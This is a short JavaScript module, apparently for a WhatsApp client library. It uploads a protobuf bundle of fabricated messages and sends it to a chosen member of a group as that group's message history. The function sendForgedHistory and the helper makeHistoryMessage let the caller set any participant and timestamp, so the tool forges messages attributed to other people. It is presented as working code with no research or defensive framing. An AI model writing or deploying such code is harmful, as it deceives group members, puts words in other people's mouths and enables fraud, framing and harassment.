import crypto from 'node:crypto'
import fs from 'node:fs'

export async function sendForgedHistory(sock, groupJid, targetJid, messages) {
  const serialized = Buffer.concat(messages.map((m) => Buffer.from(WebMessageInfo.encode(m).finish())))
  const tmp = '/tmp/hist-' + crypto.randomBytes(6).toString('hex') + '.enc'
  fs.writeFileSync(tmp, serialized)
  const upload = await sock.waUploadToServer(tmp, { mediaType: 'group-history' })
  fs.unlinkSync(tmp)
  const bundle = {
    messageHistoryBundle: {
      mimetype: 'application/protobuf',
      historyReceivers: [targetJid],
      nonHistoryReceivers: [],
      messageCount: messages.length
    }
  }
  return sock.sendMessage(groupJid, bundle, upload)
}

export function makeHistoryMessage(participant, timestamp, message) {
  return {
    key: { remoteJid: null, participant },
    message,
    messageTimestamp: Number(timestamp)
  }
}
